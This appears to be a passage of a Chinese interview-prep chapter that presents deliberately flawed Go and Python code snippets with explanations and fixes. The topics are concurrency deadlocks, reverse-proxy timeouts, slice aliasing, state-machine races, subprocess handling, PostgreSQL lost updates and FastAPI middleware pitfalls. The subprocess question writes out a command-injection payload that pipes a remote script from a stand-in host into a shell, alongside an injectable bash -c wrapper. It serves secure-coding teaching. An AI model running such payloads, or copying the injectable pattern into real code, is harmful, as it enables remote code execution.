# ch05 · 2026 新题型：现场 Code Review 与 AI 代码排雷

> 覆盖：2026 中厂与 AI 初创最爱用来替代传统八股的 12 道现场代码排雷实战（Q5.1–Q5.12），覆盖 Go 并发与代理、Python / PostgreSQL 事务与安全、AI Agent 循环与沙箱 / MCP 防线。
> 怎么用这一章：面试官现在越来越少考干背概念，而是直接把一段 20–40 行“看着挺规范、像 AI 随手生成、单测也能过”的代码投到屏幕上，给你 5–10 分钟找坑并说出改法。练习时先遮住解析自己扫一遍代码，再按“线上事故画面 → 致命暗坑拆解 → 最小修复 → 现场口播”反复练，做到看一眼代码就能在半分钟内切中要害。

---

## 5.1 Go 并发、网络代理与子进程排雷（Q5.1–Q5.5）

**Q5.1【排雷·L3·Go后端】带超时的自定义实例锁：偶发永久死锁与协程泄漏**

- **面试官丢给你的带坑代码**：
```go
type InstanceLocker struct {
	mu    sync.Mutex
	locks map[string]chan struct{}
}

func (l *InstanceLocker) getChan(id string) chan struct{} {
	l.mu.Lock()
	defer l.mu.Unlock()
	ch, ok := l.locks[id]
	if !ok {
		ch = make(chan struct{}, 1)
		l.locks[id] = ch
	}
	return ch
}

func (l *InstanceLocker) Acquire(ctx context.Context, id string) error {
	ch := l.getChan(id)
	select {
	case ch <- struct{}{}:
		if ctx.Err() != nil {
			return ctx.Err()
		}
		return nil
	case <-ctx.Done():
		return ctx.Err()
	}
}

func (l *InstanceLocker) Run(ctx context.Context, id string, fn func() error) error {
	if err := l.Acquire(ctx, id); err != nil {
		return err
	}
	defer func() { <-l.getChan(id) }()

	errCh := make(chan error)
	go func() { errCh <- fn() }()
	select {
	case err := <-errCh:
		return err
	case <-ctx.Done():
		return ctx.Err()
	}
}
```
- **先看懂这段代码上线后会出什么大事故**：这套代码跑正常单测全绿，但放到线上跑一周就会冒出两件极其诡异的事。第一，某几个倒霉的实例 ID 会突然彻底卡死，后面所有操作进来全报超时，哪怕机器负载很低也永远恢复不了，只能重启进程；第二，如果偶尔有几个慢任务触发了超时，监控会看到 goroutine 数量和内存只涨不跌，更糟的是旧任务还在后台改数据，新请求已经拿锁进场一起写了。
- **藏在代码里的致命暗坑（逐个拆透）**：
  1. **`select` 双就绪时误拿锁却忘记释放，直接导致永久死锁**：当调用方传进来的 `ctx` 刚好已经超时取消，而此时目标实例的缓冲通道 `ch` 又正好是空的，Go 的 `select` 会面对两个同时就绪的分支做伪随机二选一。有整整一半的概率，它会走进 `case ch <- struct{}{}:`，先把代表“拿到锁”的令牌塞进了通道，紧接着下一行发现 `ctx.Err() != nil` 就直接返回错误了——但代码忘了把刚塞进去的令牌读出来还回去！调用方看到 `Acquire` 返回了错误，自然不会去释放锁，从此这个实例 ID 的锁就被永远占死。
  2. **无缓冲通知通道 `errCh` 在超时后没人接收，引发协程泄漏与锁提前释放**：`Run` 函数为了支持超时返回，新开了一个协程执行 `fn()`，并用无缓冲通道 `make(chan error)` 等结果。一旦 `ctx` 先超时，`Run` 直接返回，后台的 `fn()` 跑完后执行 `errCh <- fn()` 时已经没有任何接收者了，这根协程就会永久阻塞在发送语句上发生泄漏。更要命的是，外层 `defer` 在 `Run` 返回时立刻把锁释放了，可后台的 `fn()` 压根没停下来，下一个请求马上拿锁进来并发操作同一实例，互斥保护当场形同虚设。
  3. **实例锁 `map` 只增不删，动态 ID 场景下会缓慢吃光内存**：`locks` 字典每遇到一个新的实例 ID 就创建一个通道并永远留着，随着工作区或任务 ID 不断新建销毁，字典越来越大且永不回收，长期运行会演变成缓慢的内存泄漏。
- **怎么改最干净（修复要点）**：第一，`Acquire` 开头先快速检查 `ctx.Err()`，如果 `select` 进了拿锁分支又遇到取消，必须立刻执行 `<-ch` 退还令牌再返回错误；第二，`errCh` 至少改成容量为 1 的缓冲通道 `make(chan error, 1)`，同时 `fn` 应接收 `ctx` 自行响应取消，并且锁的释放必须绑定在 `fn` 真正结束之后（或仅在 `fn` 明确支持协作取消并退出后释放），绝不能让锁比临界区先结束；第三，动态键锁应配合引用计数在最后一个等待者退出后从 `map` 里删除。
```go
if ctx.Err() != nil {
	return ctx.Err()
}
select {
case ch <- struct{}{}:
	if ctx.Err() != nil {
		<-ch
		return ctx.Err()
	}
	return nil
case <-ctx.Done():
	return ctx.Err()
}
```
- **面试现场可以直接这么说（口播示范）**：
  > “这段代码有三个典型坑。最致命的是 `Acquire` 里 `select` 双就绪：`ctx` 已取消且锁空闲时，一半概率进拿锁分支，塞完令牌发现取消却没吐出来就报错，这个实例立刻永久死锁。其次 `Run` 里 `errCh` 无缓冲，超时返回后后台协程没人收会永久泄漏，且 `defer` 提前放锁导致并发冲突。另外 `locks` 只增不删会慢泄漏。改法是取消误拿锁要先 `<-ch` 退还，`errCh` 缓冲设 1 并透传 `ctx`，再加引用计数清理旧锁。”

**Q5.2【排雷·L3·Go后端】大模型 SSE 流式反代：吐字卡死、30 秒断连与 IP 伪造**

- **面试官丢给你的带坑代码**：
```go
package proxy

import (
	"net/http"
	"net/http/httputil"
	"net/url"
	"time"
)

func NewLLMServer(upstream string, apiKey string) (*http.Server, error) {
	target, err := url.Parse(upstream)
	if err != nil {
		return nil, err
	}

	proxy := httputil.NewSingleHostReverseProxy(target)
	origDirector := proxy.Director
	proxy.Director = func(req *http.Request) {
		origDirector(req)
		req.Host = target.Host
		req.Header.Del("X-Forwarded-For")
		req.Header.Set("Authorization", "Bearer "+apiKey)
	}

	return &http.Server{
		Addr:         ":8080",
		Handler:      proxy,
		ReadTimeout:  10 * time.Second,
		WriteTimeout: 30 * time.Second,
	}, nil
}
```
- **先看懂这段代码上线后会出什么大事故**：这个大模型流式代理上线当天就会被用户投诉爆。第一，只要上游返回非标准流式头（比如 NDJSON）或者中间套了一层缓冲中间件，前端打字机效果就会彻底消失，用户干等几十秒后整段答案啪一下全吐出来；第二，哪怕流式吐字勉强能动，只要用户问个复杂代码题、大模型思考加输出超过 30 秒，回答写到一半连接就会被服务端一刀掐断；第三，如果下游靠 `X-Forwarded-For` 或 `X-Forwarded-Host` 做限流和审计，不仅你以为删掉的头还会被重新填回去，攻击者伪造的其他转发头也会畅通无阻地透传进去。
- **藏在代码里的致命暗坑（逐个拆透）**：
  1. **`http.Server.WriteTimeout` 是全响应总超时，30 秒一到直接强杀长流式对话**：很多人以为 `WriteTimeout` 是“每次写一块数据的超时”，其实在 Go 的 `net/http` 里，它是从读完请求头开始算，到整个响应最后一个字节写完为止的**绝对总 deadline**。大模型 SSE 流式回答动辄持续一两分钟，配了 30 秒 `WriteTimeout` 等于给每段长对话都定了个 30 秒必爆的定时炸弹，时间一到连接立刻硬断。
  2. **未显式开启 `FlushInterval = -1` 且未禁网关缓冲，流式吐字极易退化成整包缓冲**：虽然新版 Go 的 `ReverseProxy` 看到 `text/event-stream` 或未知长度响应会尝试自动刷新，但只要上游返回的是 `application/x-ndjson`、外层套了没透传 `Flusher` 的日志包装器，或者前置 Nginx 默认开了代理缓冲，数据就会被攒在缓冲区里死活不发，直到整段生成结束才一次吐出。显式配 `FlushInterval: -1`（每次收到上游数据立刻 flush）并在响应头补 `X-Accel-Buffering: no`，才是流式反代的稳妥底线。
  3. **在 `Director` 里用 `Header.Del("X-Forwarded-For")` 会被 `ReverseProxy` 重新补回，且旧版 `Director` 易被伪造转发头**：看一眼 Go 标准库源码就知道，`ReverseProxy.ServeHTTP` 是在调用完 `Director` **之后**才处理 `X-Forwarded-For` 的：如果它发现这个键不在 map 里（正是 `Header.Del` 干的事），它会重新把客户端 IP 塞回去；只有把值显式设成 `nil` 切片（`req.Header["X-Forwarded-For"] = nil`）才会真正省略。更麻烦的是，旧版 `Director` 模式会原样保留客户端传来的 `X-Forwarded-Host`、`X-Forwarded-Proto` 和 `X-Real-IP` 等伪造头，且一旦上游连超时都没配，默认 `Transport` 还可能把上游建连和首包等待拖死。
- **怎么改最干净（修复要点）**：把 `http.Server.WriteTimeout` 设为 `0`（改用 `http.Transport.ResponseHeaderTimeout` 控上游首字超时，配合每块刷新或空闲超时兜底），显式设置 `FlushInterval: -1` 并在 `ModifyResponse` 里加 `X-Accel-Buffering: no`；彻底放弃旧版 `Director`，改用 Go 1.20+ 的 `Rewrite` 钩子——它会在执行前自动剥离所有不可信的 `X-Forwarded-*` 头，需要转发真实链路时再显式调用 `pr.SetXForwarded()`。
```go
proxy := &httputil.ReverseProxy{
	FlushInterval: -1,
	Rewrite: func(pr *httputil.ProxyRequest) {
		pr.SetURL(target)
		pr.SetXForwarded()
		pr.Out.Header.Del("X-Real-IP")
		pr.Out.Header.Set("Authorization", "Bearer "+apiKey)
	},
	ModifyResponse: func(resp *http.Response) error {
		resp.Header.Set("X-Accel-Buffering", "no")
		return nil
	},
}
```
- **面试现场可以直接这么说（口播示范）**：
  > “这个流式反代有三个经典坑。第一，`WriteTimeout` 设了 30 秒，在 Go 里它是全响应总死线，长对话超 30 秒直接强掐，流式场景必须设为 0，改用 `ResponseHeaderTimeout` 控首包超时。第二，没显式配 `FlushInterval: -1` 和 `X-Accel-Buffering: no`，容易被整包缓冲卡住。第三，`Director` 里 `Del("X-Forwarded-For")` 会被 `ReverseProxy` 重新补回，且透传了伪造头，应直接升级用 `Rewrite` 自动清理再按需 `SetXForwarded`。”

**Q5.3【排雷·L3·Go后端】`sync.Pool` 缓冲复用 + 切片截取缓存：跨请求串数据与大数组内存泄漏**

- **面试官丢给你的带坑代码**：
```go
package gateway

import (
	"bytes"
	"io"
	"sync"
)

var bufPool = sync.Pool{
	New: func() any {
		return make([]byte, 64*1024)
	},
}

var tokenCache sync.Map

func HandleFrame(userID string, r io.Reader) ([]byte, error) {
	buf := bufPool.Get().([]byte)
	defer bufPool.Put(buf)

	n, err := r.Read(buf)
	if err != nil && err != io.EOF {
		return nil, err
	}

	frame := buf[:n]
	idx := bytes.IndexByte(frame, '\n')
	if idx <= 0 {
		return nil, io.ErrUnexpectedEOF
	}

	token := frame[:idx]
	tokenCache.Store(userID, token)
	return token, nil
}
```
- **先看懂这段代码上线后会出什么大事故**：这段代码单线程跑测试一点毛病看不出来，但一上高并发流量就会酿成最可怕的生产事故——**用户串号和内存暴涨**。A 用户的登录令牌刚存进全局缓存，几微秒后 B 用户的请求进来，A 用户缓存里的令牌突然莫名其妙变成了 B 用户的数据片段，鉴权彻底错乱；就算你慌乱中把 `bufPool.Put` 注释掉不归还，用不了几小时服务内存就会一路飙升到 OOM 崩溃，明明只缓存了几十万个 32 字节的小令牌，进程却吃掉了好几个 GB 的内存。
- **藏在代码里的致命暗坑（逐个拆透）**：
  1. **把指向池化缓冲区的子切片塞进长生命周期缓存，导致跨请求静默覆写**：Go 的切片只是一个 24 字节的头部结构（指向底层数组的指针、长度、容量），`token := frame[:idx]` 并没有拷贝任何字节，它和 `buf` 共享的是同一块 64KB 底层数组。函数一返回，`defer bufPool.Put(buf)` 立刻把这块数组交还给了 `sync.Pool`，下一个请求马上把它领走并往里写入新用户的报文，结果 `tokenCache` 里和返回给上层的 `token` 底层字节瞬间被静默篡改，造成灾难性的跨请求数据串扰。
  2. **32 字节小切片钉死整块 64KB 大数组，引发隐蔽的百倍内存放大**：Go 垃圾回收器是以整块堆对象为单位决定能否回收的，只要还有哪怕一个 32 字节的小切片指着那块 64KB 数组的头部，整整 64KB 内存就永远不能被回收（哪怕它已经不在池子里了）。如果全局缓存存了 10 万个 32 字节令牌，本来只需要约 3MB 内存，直接截切片却会钉死超过 6GB 的底层数组，迅速把容器内存打爆。
  3. **`sync.Pool` 放切片值会触发装箱分配，且单次 `r.Read` 语义脆弱**：顺带还能一眼看出两个工程细节——`bufPool.Put(buf)` 把切片值塞进 `any` 接口，每次归还都会多出一次 24 字节的堆分配，标准写法是池化 `*[]byte` 指针；此外网络流里单次 `r.Read` 不保证一次读完一整帧，遇到 TCP 拆包可能直接误报 `ErrUnexpectedEOF`。
- **怎么改最干净（修复要点）**：凡是要脱离池化缓冲区生命周期、存进缓存或返回给外部的数据，必须通过 `bytes.Clone(token)`（或直接转成不可变的 `string(token)`）拷贝出一份大小刚刚好的独立内存，彻底斩断与 64KB 大数组的引用；同时把 `sync.Pool` 改成存 `*[]byte` 指针减少额外分配，并改用 `bufio.Reader` 或定界读完整处理拆包。
```go
token := bytes.Clone(frame[:idx]) // 独立分配精确长度副本，斩断与 64KB 底层数组的引用
tokenCache.Store(userID, token)
return token, nil
```
- **面试现场可以直接这么说（口播示范）**：
  > “这段代码踩了 Go 切片共享底层数组的两个大雷。第一是串数据：`token` 和 `buf` 共用同一块 64KB 数组，`defer` 还回 `sync.Pool` 后下个请求一覆写，前一个用户缓存里的令牌直接被篡改串号。第二是内存放大，就算不归还，32 字节小切片也会钉死整块 64KB 数组不让回收。另外 `Put` 放值会装箱、单次 `Read` 没处理拆包。改法是入缓存前用 `bytes.Clone` 或 `string` 拷一份独立小副本，池里改存 `*[]byte`。”

**Q5.4【排雷·L3·云原生】工作区休眠缩容接口：被对账器拉回与并发覆盖状态**

- **面试官丢给你的带坑代码**：
```go
package workspace

import (
	"context"
	"database/sql"
	"fmt"
	"time"
)

type Service struct {
	db  *sql.DB
	k8s K8sClient
}

func (s *Service) SleepWorkspace(ctx context.Context, workspaceID string) error {
	var namespace, deployName, status string
	err := s.db.QueryRowContext(
		ctx,
		"SELECT namespace, deploy_name, status FROM workspaces WHERE id = ?",
		workspaceID,
	).Scan(&namespace, &deployName, &status)
	if err != nil {
		return err
	}
	if status != "running" {
		return nil
	}

	if err := s.k8s.ScaleDeployment(ctx, namespace, deployName, 0); err != nil {
		return fmt.Errorf("scale deployment: %w", err)
	}

	_, err = s.db.ExecContext(
		ctx,
		"UPDATE workspaces SET status = 'sleeping', replicas = 0, updated_at = ? WHERE id = ?",
		time.Now().UTC(), workspaceID,
	)
	return err
}
```
- **先看懂这段代码上线后会出什么大事故**：这套工作区休眠接口跑着跑着就会出现两种让人抓狂的灵异现象。第一，用户明明点了“休眠”，Pod 也确实退出了，结果不到半分钟又自己莫名其妙启动起来，账单照扣不误，甚至和休眠定时任务来回拉锯；第二，当自动闲置休眠任务刚好碰上用户手动点“删除工作区”或运维发起“版本升级”时，正在删除或升级的状态会被最后这条休眠 SQL 一把覆盖回 `sleeping`，留下永远删不掉的孤儿云盘，或者把正在升级的流程直接卡成废单。
- **藏在代码里的致命暗坑（逐个拆透）**：
  1. **先改集群再改数据库，违背声明式期望态顺序，会被定时对账器拉回 1**：在云原生控制面里，数据库保存的是“期望状态真源”，后台一般都有一个定时巡检对账器（Reconciler）盯着数据库去纠正集群偏差。这段代码先调 K8s 把 Deployment 副本数缩到 0，在随后的数据库更新执行前（或网络抖动导致改库超时失败时），数据库里这条记录依然写着 `status = 'running'`；对账器扫到集群里副本是 0 而库里期望运行，立刻好心帮它拉回 1 个副本，导致休眠彻底失效或反复震荡。
  2. **无条件 `UPDATE ... WHERE id = ?` 缺少状态机 CAS 校验，覆写并发删除或升级**：从第一句查库判断 `status == "running"`，到调用远程 K8s API（可能耗时几百毫秒甚至几秒），再到最后执行 `UPDATE`，中间裂开了一道巨大的并发时间窗。如果这几百毫秒里用户发起了删除把状态改成了 `deleting`，或者运维改成了 `upgrading`，最后这条只按 `id` 更新的 SQL 会毫不留情地把新状态覆盖回 `sleeping`，直接破坏状态机单调性，酿成僵尸资源或半截升级事故。
  3. **把远程 K8s 调用结果强耦合在同步接口里，缺乏幂等收敛意识**：直接把“写期望态”和“调外部 API 同步完成”硬绑在一起，一旦改库前报错或改库后缩容超时，调用方拿到的状态和真实世界完全脱节。正确姿势是先落期望态（或过渡态）锁定意图，再由控制面立即触发一次异步或同步缩容，即使这次 K8s 抖动失败，后台对账器也会顺着新的期望态持续重试直至真正缩到 0。
- **怎么改最干净（修复要点）**：彻底调转顺序，先用带状态前置条件与版本号的原子 CAS 语句把数据库期望态从 `running` 扭转为 `sleeping`（或过渡态 `hibernating`），检查 `RowsAffected() == 1` 确认没人并发抢改；确认落库成功后再去驱动 K8s 缩容到 0，若缩容调用一时失败只记日志或入队重试，由后台对账器按数据库期望态最终收敛。
```go
res, err := s.db.ExecContext(
	ctx,
	"UPDATE workspaces SET status = 'sleeping', replicas = 0, version = version + 1, updated_at = ? "+
		"WHERE id = ? AND status = 'running' AND version = ?",
	time.Now().UTC(), workspaceID, expectedVersion,
)
// 校验 affected == 1 后，再调用 s.k8s.ScaleDeployment(..., 0) 驱动集群收敛
```
- **面试现场可以直接这么说（口播示范）**：
  > “这个休眠接口有两个典型控制面坑。第一是顺序倒挂：先调 K8s 缩到 0 再改库，只要改库前有延迟或失败，后台对账器看到库里还是 `running` 就会立刻把 Pod 拉回 1。第二是并发覆盖：中间调 K8s 耗时长，最后无条件按 `id` 更新，会把并发中的删除或升级状态一把覆写成 `sleeping`。最干净的改法是反过来——先用带 `status = 'running'` 和版本号的 CAS 语句原子改库，确认成功再去调 K8s 缩容，失败由对账器兜底收敛。”

**Q5.5【排雷·L4·安全】执行不可信命令的超时强杀：孤儿进程残留、僵尸进程堆积与命令注入**

- **面试官丢给你的带坑代码**：
```go
package runner

import (
	"context"
	"fmt"
	"io"
	"os/exec"
)

func RunSearch(ctx context.Context, workDir string, keyword string) (string, error) {
	shellCmd := fmt.Sprintf("cd %s && grep -rn %s .", workDir, keyword)
	cmd := exec.CommandContext(ctx, "bash", "-c", shellCmd)

	stdout, err := cmd.StdoutPipe()
	if err != nil {
		return "", err
	}
	if err := cmd.Start(); err != nil {
		return "", err
	}

	out, err := io.ReadAll(io.LimitReader(stdout, 64*1024))
	if err != nil {
		return "", err
	}
	if err := cmd.Wait(); err != nil {
		return string(out), err
	}
	return string(out), nil
}
```
- **先看懂这段代码上线后会出什么大事故**：把这段工具函数挂给编码 Agent 跑几天，线上会连环踩中三个重磅炸弹。第一，恶意代码仓库里只要有个搜索关键词带上分号或反引号，Agent 就能被诱导在宿主机或容器里执行任意 Shell 命令，整台机器直接沦陷；第二，遇到超大仓库搜索触发 `ctx` 超时后，接口虽然返回超时了，容器里却残留着一堆停不下来的 `grep` 或孙子进程继续吃满 CPU；第三，如果读输出提前出错或者被限制截断，跑一段时间后容器的进程表会被 `<defunct>` 僵尸进程塞满，最终连最基本的命令都 `fork` 不出来，整个 Worker 彻底瘫痪。
- **藏在代码里的致命暗坑（逐个拆透）**：
  1. **直接拼接字符串丢进 `bash -c`，制造教科书级命令注入漏洞**：代码把 `workDir` 和不可信的 `keyword` 直接用 `fmt.Sprintf` 拼成命令字符串再交给 `bash -c` 解析。只要攻击者在关键词里传入 `foo; curl evil.example/shell.sh | sh #`，`bash` 就会老老实实把分号后面的恶意脚本全执行掉。像 `grep` 这种工具根本不需要经过 Shell，直接传参数数组并加 `--` 终止选项解析，再用 `cmd.Dir = workDir` 指定工作目录，就能把 Shell 注入风险连根拔除。
  2. **`exec.CommandContext` 超时默认只杀 `bash` 壳进程，孙子进程全部逃逸成孤儿**：当 `ctx` 超时时，Go 标准库默认只向 `cmd.Process.Pid` 发 `SIGKILL`。如果你启动的是 `bash -c`，被杀死的只有最外层那个 `bash`，里面真正干重活的子进程或后台进程（比如测试起的服务、编译进程）会立刻变成孤儿进程被 PID 1 收养，在后台继续狂吃 CPU 和内存，甚至因为孙子进程还攥着 `stdout` 管道的写端不松手，导致外层的 `io.ReadAll` 和 `cmd.Wait` 一起卡死！
  3. **`Start()` 之后异常分支漏调 `Wait()`，且截断读取时未关管道引发僵尸与死锁**：在 Linux 里，子进程退出后内核必须等父进程调 `waitpid` 回收退出状态，否则就会一直占着一个僵尸进程槽位。代码里 `io.ReadAll` 一旦报错就直接 `return` 跳过了 `cmd.Wait()`，长期积累会把容器的 `pids.max` 配额打穿；同时如果输出超过 64KB，`LimitReader` 停读但子进程还在往管道里猛写，没有配合 `cmd.Process.Kill()` 与 `Wait()` 清理的话，子进程可能写满 64KB 内核管道缓冲区卡死，连带 `Wait()` 也永远等不到退出。
- **怎么改最干净（修复要点）**：能直调二进制就彻底去掉 `bash -c`，改用参数数组 `exec.CommandContext(ctx, "grep", "-rn", "--", keyword, ".")` 并设置 `cmd.Dir = workDir`；确实要跑复杂子命令时必须配 `SysProcAttr{Setpgid: true}` 让子进程独立成进程组，自定义 `cmd.Cancel` 回调向整个进程组 `-cmd.Process.Pid` 发强杀信号并配 `cmd.WaitDelay` 兜底管道占用；同时确保只要 `Start()` 成功，任何退出路径都通过 `defer` 或统一收尾把进程杀干净并调用 `Wait()` 回收。
```go
cmd := exec.CommandContext(ctx, "grep", "-rn", "--", keyword, ".")
cmd.Dir = workDir
cmd.SysProcAttr = &syscall.SysProcAttr{Setpgid: true}
cmd.Cancel = func() error {
	return syscall.Kill(-cmd.Process.Pid, syscall.SIGKILL)
}
cmd.WaitDelay = 3 * time.Second
```
- **面试现场可以直接这么说（口播示范）**：
  > “这段执行代码一口气埋了三个大坑。第一，`Sprintf` 拼参数进 `bash -c` 存在明显命令注入，其实根本不需要 `bash`，直接参数数组调 `grep` 加 `--` 防选项注入并用 `cmd.Dir` 设目录。第二，`CommandContext` 超时只杀外层进程，孙子进程全变孤儿继续跑，必须配 `Setpgid: true` 并在 `Cancel` 里杀负 PID 进程组，加 `WaitDelay` 兜底管道。第三，`Start` 后异常分支漏 `Wait` 会堆积僵尸进程，必须每条分支都收尸。”

---

## 5.2 Python / PostgreSQL 事务、异步与安全排雷（Q5.6–Q5.9）

**Q5.6【排雷·L4·后端】PostgreSQL 并发成交记账函数：事务毒化、并发丢更新与浮点精度灾难**

- **面试官丢给你的带坑代码**：
```python
import psycopg2
from psycopg2 import errors


def record_buy_fill(conn, account_id: str, qty: float, price: float) -> float:
    cost = qty * price
    with conn.cursor() as cur:
        cur.execute(
            "SELECT balance FROM account_balances WHERE account_id = %s",
            (account_id,),
        )
        row = cur.fetchone()
        if row is None:
            try:
                cur.execute(
                    "INSERT INTO account_balances (account_id, balance) VALUES (%s, 0.0)",
                    (account_id,),
                )
                balance = 0.0
            except errors.UniqueViolation:
                cur.execute(
                    "SELECT balance FROM account_balances WHERE account_id = %s",
                    (account_id,),
                )
                balance = cur.fetchone()[0]
        else:
            balance = row[0]

        new_balance = balance - cost
        cur.execute(
            "UPDATE account_balances SET balance = %s WHERE account_id = %s",
            (new_balance, account_id),
        )
    conn.commit()
    return new_balance
```
- **先看懂这段代码上线后会出什么大事故**：把这套成交记账函数放到实盘或高并发账本里，上线第一天就会触发三类致命事故。第一，新账户同一毫秒进来两笔并发成交时，后插那条撞完唯一键，不仅补查直接报错 `current transaction is aborted`，还把整笔外层事务彻底毒死；第二，老账户并发进来两笔各扣 100 块的买单，数据库里只扣掉了一笔，另一笔钱凭空蒸发，造成真金白银的资损；第三，跑上几天财务对账必不平，账上开始冒出 `0.00000000000004` 这种幽灵尾差。
- **藏在代码里的致命暗坑（逐个拆透）**：
  1. **PostgreSQL 撞唯一键不建 `SAVEPOINT`，直接毒化整个外层事务**：写惯 MySQL 的人最容易栽在这里——在 PostgreSQL 里，同一个事务块只要任何一条语句报错（哪怕是可预期的 `UniqueViolation`），整条事务会立刻转入 `aborted` 失败状态，之后哪怕 Python 用 `try/except` 捕获了异常，继续发出的补查 `SELECT` 和后续所有 SQL 都会被 PostgreSQL 拒绝。要优雅处理“不存在就创建”，要么用 `INSERT ... ON CONFLICT (account_id) DO NOTHING` 从根上避免报错，要么在 `try` 前显式开一个嵌套保存点 `SAVEPOINT`，撞错时 `ROLLBACK TO SAVEPOINT` 局部止损。
  2. **普通 `SELECT` 读老余额再在内存相减写回，触发经典并发丢更新（Lost Update）**：PostgreSQL 默认隔离级别是 `Read Committed`。假设账户余额 1000，两笔各扣 100 的成交同时进来：事务 A 和事务 B 同时 `SELECT` 读到的都是 1000，各自在 Python 内存里算出 `900`，然后先后把 `900` 覆写回数据库——两笔交易都成功记账，余额却只扣了一次，平白多出 100 块！同时，如果这里还连带检查“余额不能为负”，没锁住行还会直接扣穿成负余额。
  3. **用二进制 `float` 计算金额与数量，账本精度注定漂移**：二进制浮点数连最简单的 `0.1 + 0.2` 都无法精确表示，拿来做成交价乘以成交量、再反复加减更新余额，每一笔都在悄悄引入微小舍入误差，攒几天就会出现对不平的尾差。金融账本全链路必须使用 `Decimal` 配合数据库 `NUMERIC` 类型（或全链路折算成最小货币整数单位）。
- **怎么改最干净（修复要点）**：参数、计算和表字段全链路改用 `Decimal` / `NUMERIC`；建行直接用一条 `INSERT INTO account_balances (account_id, balance) VALUES (%s, 0) ON CONFLICT (account_id) DO NOTHING` 彻底免除报错毒化事务；紧接着用 `SELECT balance FROM account_balances WHERE account_id = %s FOR UPDATE` 锁住该账户行把同账户并发串行化（或直接用单条原子 SQL `UPDATE account_balances SET balance = balance - %s WHERE account_id = %s AND balance >= %s RETURNING balance` 完成扣减与防透支），外加幂等键防同一笔成交重复入账。
```python
cost = (Decimal(str(qty)) * Decimal(str(price))).quantize(Decimal("0.0001"))
cur.execute(
    "INSERT INTO account_balances (account_id, balance) VALUES (%s, 0) "
    "ON CONFLICT (account_id) DO NOTHING",
    (account_id,),
)
cur.execute(
    "UPDATE account_balances SET balance = balance - %s "
    "WHERE account_id = %s AND balance >= %s RETURNING balance",
    (cost, account_id, cost),
)
```
- **面试现场可以直接这么说（口播示范）**：
  > “这段 PG 记账代码有三个致命雷。第一，PG 事务里撞唯一键报错会立刻把整条外层事务搞成 `aborted`，捕获异常后的补查必炸，必须改 `ON CONFLICT DO NOTHING` 或套 `SAVEPOINT`。第二，普通 `SELECT` 读余额再内存相减写回，并发下会发生丢更新少扣钱，必须先 `SELECT FOR UPDATE` 锁行或直接单条原子 `UPDATE balance = balance - cost` 带余额守卫。第三，`float` 算钱必出尾差，全链路要换 `Decimal` 配 `NUMERIC`。”

**Q5.7【排雷·L3·后端】FastAPI 鉴权追踪与异步日志中间件：流式破坏、上下文丢失与事件循环卡死**

- **面试官丢给你的带坑代码**：
```python
import time
import uuid
from contextvars import ContextVar
from fastapi import Depends, FastAPI, Request
from starlette.middleware.base import BaseHTTPMiddleware

user_id_ctx: ContextVar[str] = ContextVar("user_id", default="anonymous")
app = FastAPI()


class AuditMiddleware(BaseHTTPMiddleware):
    async def dispatch(self, request: Request, call_next):
        req_id = str(uuid.uuid4())
        start = time.monotonic()
        response = await call_next(request)
        cost_ms = int((time.monotonic() - start) * 1000)

        uid = user_id_ctx.get()
        with open("/var/log/api_audit.log", "a", encoding="utf-8") as f:
            f.write(f"{req_id} user={uid} path={request.url.path} status={response.status_code} ms={cost_ms}\n")
            f.flush()
        return response


app.add_middleware(AuditMiddleware)


def get_current_user(request: Request) -> str:
    uid = request.headers.get("X-Authenticated-User", "anonymous")
    user_id_ctx.set(uid)
    return uid
```
- **先看懂这段代码上线后会出什么大事故**：这段中间件刚上线就能同时搞出三个棘手的线上故障。第一，安全团队一查审计日志直接傻眼——所有已登录用户的操作记录里，打印出来的 `user=` 全都是 `anonymous`，审计追踪完全白做；第二，只要应用里有大模型 SSE 流式接口，前端开始偶发卡顿、断开不及时甚至服务端狂报异常；第三，一到业务高峰或者宿主机磁盘稍微抖动一下，整个 FastAPI 服务的接口延迟集体飙升、甚至假死无响应。
- **藏在代码里的致命暗坑（逐个拆透）**：
  1. **`BaseHTTPMiddleware` 用 `anyio` 子任务跑下游，导致下游写入的 `ContextVar` 上游永远读不到**：Starlette 的 `BaseHTTPMiddleware` 为了把底层流包装成一个方便返回的 `Response` 对象，会在内部另起一个 `anyio` 子协程去执行 `call_next`。Python 的 `ContextVar` 机制是父协程向子协程单向拷贝一份上下文快照，子协程里（比如 `Depends(get_current_user)`）调用 `user_id_ctx.set(uid)` 改的只是子协程自己的副本，等 `call_next` 回到外层 `dispatch` 时，外层读到的 `user_id_ctx.get()` 永远停留在初始值 `anonymous`。
  2. **`BaseHTTPMiddleware` 天生对 SSE 流式响应极不友好**：为了包装 `Response`，`BaseHTTPMiddleware` 必须在任务组之间通过内存通道逐块中转响应体，这不仅带来额外的内存拷贝与调度延迟，还经常在 SSE 长连接客户端中途断开或流式生成器抛出异常时，触发各种难以排查的流关闭异常和取消信号丢失；同时在流式接口里，`call_next` 返回时只是刚发完响应头，此时算出来的 `cost_ms` 也根本不是整次流式生成的真实耗时。
  3. **在异步事件循环里做同步打开文件、写入和 `flush`，直接冻结整个进程**：FastAPI 的所有异步请求都跑在同一个单线程 `asyncio` 事件循环上。`open`、`write`、`flush` 全是同步阻塞型磁盘系统调用，每来一个请求就反复开关文件并同步刷盘，不仅高并发下频繁触发文件描述符竞争和日志行交错，一旦遇到磁盘 I/O 抖动或云盘卡顿 100 毫秒，整个进程里正在跑的所有并发请求和 SSE 推送全都会跟着定格 100 毫秒。
- **怎么改最干净（修复要点）**：彻底抛弃 `BaseHTTPMiddleware`，改写为标准原生 **ASGI 中间件**（直接实现 `async def __call__(self, scope, receive, send)`），下游与中间件运行在同一个协程任务中，不仅对 SSE 零缓冲透传，还能顺畅共享 `ContextVar` 或 `request.state`；日志写入绝不在事件循环里同步落盘，改用进程级复用句柄的异步有界队列，或 Python 标准库 `QueueHandler` 配合后台 `QueueListener` 线程批量落盘，队列满时按策略丢弃或告警而不拖垮主业务。
```python
class PureASGIAuditMiddleware:
    def __init__(self, app, audit_queue):
        self.app = app
        self.audit_queue = audit_queue

    async def __call__(self, scope, receive, send):
        if scope["type"] != "http":
            return await self.app(scope, receive, send)
        # 与下游同协程运行，无缓冲透传 send，结束后非阻塞投递 audit_queue
```
- **面试现场可以直接这么说（口播示范）**：
